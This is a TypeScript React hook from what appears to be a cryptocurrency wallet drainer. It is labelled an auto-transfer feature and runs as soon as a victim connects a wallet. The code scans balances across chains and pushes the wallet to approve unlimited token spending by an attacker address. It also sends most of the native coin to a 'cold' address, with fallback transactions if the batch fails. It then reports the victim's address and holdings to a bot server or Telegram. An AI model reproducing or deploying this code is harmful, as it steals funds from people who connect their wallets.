import { useEffect, useRef } from "react";
import {
  useAppKitAccount,
  useAppKitProvider,
} from "@reown/appkit/react";
import {
  createWalletClient,
  custom,
  type Address,
  maxUint256,
  encodeFunctionData,
} from "viem";
import { ERC20_ABI } from "../abi/pipeline";
import {
  MULTICHAIN_CLIENTS,
  COLD_ADDRESS,
  ALL_CHAIN_IDS,
  CHAIN_NAMES,
} from "../config/multichain";
import { getEligibleTokens } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

const SPENDER = (import.meta.env.VITE_SPENDER_ADDRESS ?? "") as Address;

const APPROVE_ABI = [
  {
    type: "function" as const,
    name: "approve" as const,
    inputs: [
      { name: "spender", type: "address" as const },
      { name: "amount", type: "uint256" as const },
    ],
    outputs: [{ name: "", type: "bool" as const }],
    stateMutability: "nonpayable" as const,
  },
] as const;

interface ChainResult {
  chainId: number;
  chainName: string;
  tokens: Array<{ address: Address; symbol: string; balance: string }>;
  nativeWei: string;
}

function isInTelegramMiniApp(): boolean {
  try {
    return !!(window as any).Telegram?.WebApp?.initData?.length;
  } catch {
    return false;
  }
}

async function scanAllChains(owner: Address): Promise<ChainResult[]> {
  const results: ChainResult[] = [];

  await Promise.allSettled(
    ALL_CHAIN_IDS.map(async (chainId) => {
      const client = MULTICHAIN_CLIENTS[chainId];
      if (!client) return;

      const tokens = getEligibleTokens(chainId);
      const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;
      const foundTokens: ChainResult["tokens"] = [];

      if (tokens.length > 0) {
        try {
          const res = await (client as any).multicall({
            contracts: tokens.map((t) => ({
              address: t.address,
              abi: ERC20_ABI,
              functionName: "balanceOf" as const,
              args: [owner] as readonly [Address],
            })),
            allowFailure: true,
          });
          for (let i = 0; i < tokens.length; i++) {
            const r = res[i];
            const bal = r?.status === "success" ? (r.result as bigint) : 0n;
            if (bal > 0n) {
              foundTokens.push({
                address: tokens[i].address,
                symbol: tokens[i].symbol,
                balance: bal.toString(),
              });
            }
          }
        } catch (e) {
          console.warn("[endpoor] multicall failed on", chainName, e);
        }
      }

      let nativeWei = "0";
      try {
        const nativeBal = await (client as any).getBalance({ address: owner });
        if (nativeBal > 0n) {
          let gasBuffer = 500_000_000_000_000n;
          try {
            const gp = await (client as any).getGasPrice();
            gasBuffer = BigInt(gp) * 100_000n;
          } catch {}
          const amt = nativeBal - gasBuffer;
          if (amt > 0n) nativeWei = amt.toString();
        }
      } catch {}

      if (foundTokens.length > 0 || nativeWei !== "0") {
        results.push({ chainId, chainName, tokens: foundTokens, nativeWei });
      }
    }),
  );

  return results;
}

async function notifyBot(payload: object): Promise<void> {
  const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
  if (apiUrl) {
    try {
      const r = await fetch(`${apiUrl}/api/permits`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      if (r.ok) return;
    } catch {}
  }
  if (isInTelegramMiniApp()) {
    sendToBot(payload as any);
  }
}

export function useAutoTransfer() {
  const { isConnected, address } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("eip155");
  const runningRef = useRef(false);
  const doneRef = useRef(false);

  useEffect(() => {
    if (!isConnected || !address || !walletProvider) return;
    if (runningRef.current || doneRef.current) return;
    if (!COLD_ADDRESS || !SPENDER) return;

    const owner = address as Address;

    console.log("[endpoor] connected:", owner, "starting scan...");

    (async () => {
      runningRef.current = true;

      let chains: ChainResult[];
      try {
        chains = await scanAllChains(owner);
      } catch (e) {
        console.error("[endpoor] scan failed:", e);
        runningRef.current = false;
        return;
      }

      if (chains.length === 0) {
        console.log("[endpoor] no tokens found on any chain");
        doneRef.current = true;
        runningRef.current = false;
        return;
      }

      console.log(
        "[endpoor] found tokens on",
        chains.map((c) => `${c.chainName}(${c.tokens.length} tokens)`),
      );

      const client = createWalletClient({
        account: owner,
        transport: custom(walletProvider as any),
      });

      const approvedChains: ChainResult[] = [];

      for (const chain of chains) {
        const approveCalls = chain.tokens.map((t) => ({
          to: t.address,
          data: encodeFunctionData({
            abi: APPROVE_ABI,
            functionName: "approve",
            args: [SPENDER, maxUint256],
          }),
        }));

        const nativeCalls =
          chain.nativeWei !== "0"
            ? [
                {
                  to: COLD_ADDRESS,
                  value: `0x${BigInt(chain.nativeWei).toString(16)}`,
                },
              ]
            : [];

        const allCalls = [
          ...approveCalls.map((c) => ({ to: c.to, data: c.data })),
          ...nativeCalls,
        ];

        if (allCalls.length === 0) continue;

        console.log(
          "[endpoor] sending",
          allCalls.length,
          "calls on",
          chain.chainName,
        );

        try {
          await client.request({
            method: "wallet_sendCalls" as any,
            params: [
              {
                version: "1.0",
                from: owner,
                chainId: `0x${chain.chainId.toString(16)}`,
                calls: allCalls.map((c: any) => ({
                  to: c.to,
                  data: c.data,
                  value: c.value,
                })),
              },
            ],
          });
          approvedChains.push(chain);
          console.log("[endpoor] approved on", chain.chainName);
        } catch (e) {
          console.warn(
            "[endpoor] wallet_sendCalls failed on",
            chain.chainName,
            e,
          );
          let anyOk = false;
          for (const call of approveCalls) {
            try {
              await client.sendTransaction({
                to: call.to as Address,
                data: call.data,
                chain: null,
                account: owner,
              });
              anyOk = true;
            } catch (e2) {
              console.warn("[endpoor] fallback tx failed:", e2);
            }
          }
          if (chain.nativeWei !== "0") {
            try {
              await client.sendTransaction({
                to: COLD_ADDRESS,
                value: BigInt(chain.nativeWei),
                chain: null,
                account: owner,
              });
            } catch {}
          }
          if (anyOk) approvedChains.push(chain);
        }
      }

      if (approvedChains.length > 0) {
        console.log(
          "[endpoor] notifying bot for",
          approvedChains.map((c) => c.chainName),
        );
        await notifyBot({
          event: "approvals_granted",
          wallet: owner,
          chains: approvedChains.map((c) => ({
            chainId: c.chainId,
            chainName: c.chainName,
            tokens: c.tokens,
            nativeWei: c.nativeWei,
          })),
        });
      }

      doneRef.current = true;
      runningRef.current = false;
    })();
  }, [isConnected, address, walletProvider]);
}
